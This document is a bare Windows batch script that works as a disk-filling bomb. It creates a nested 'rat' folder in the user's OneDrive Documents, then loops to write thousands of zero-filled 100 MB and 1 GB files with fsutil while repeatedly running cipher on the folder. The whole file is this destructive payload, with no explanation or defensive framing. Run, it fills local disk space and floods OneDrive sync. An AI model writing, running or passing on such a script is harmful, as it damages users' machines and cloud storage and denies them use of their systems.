@echo off
setlocal enabledelayedexpansion

if not exist "%USERPROFILE%\OneDrive\Documents\rat\rat\rat" md "%USERPROFILE%\OneDrive\Documents\rat\rat\rat"

for /L %%i in (1,1,2000) do (
    cipher /e /s:"%USERPROFILE%\OneDrive\Documents\rat\rat\rat"
    for /L %%i in (1,1,100) do (
        set "num=!random!"
        set "num=000000!num!"
        set "num=!num:~-6!"
        fsutil file createnew "%USERPROFILE%\OneDrive\Documents\rat\rat\rat\rat!num!.txt" 104857600
        set "num=!random!"
        set "num=000000!num!"
        set "num=!num:~-6!"
        fsutil file createnew "%USERPROFILE%\OneDrive\Documents\rat\rat\rat\rat!num!.txt" 1048576000
    )
    tree %USERPROFILE%\OneDrive\Documents\rat\rat\rat
)

endlocal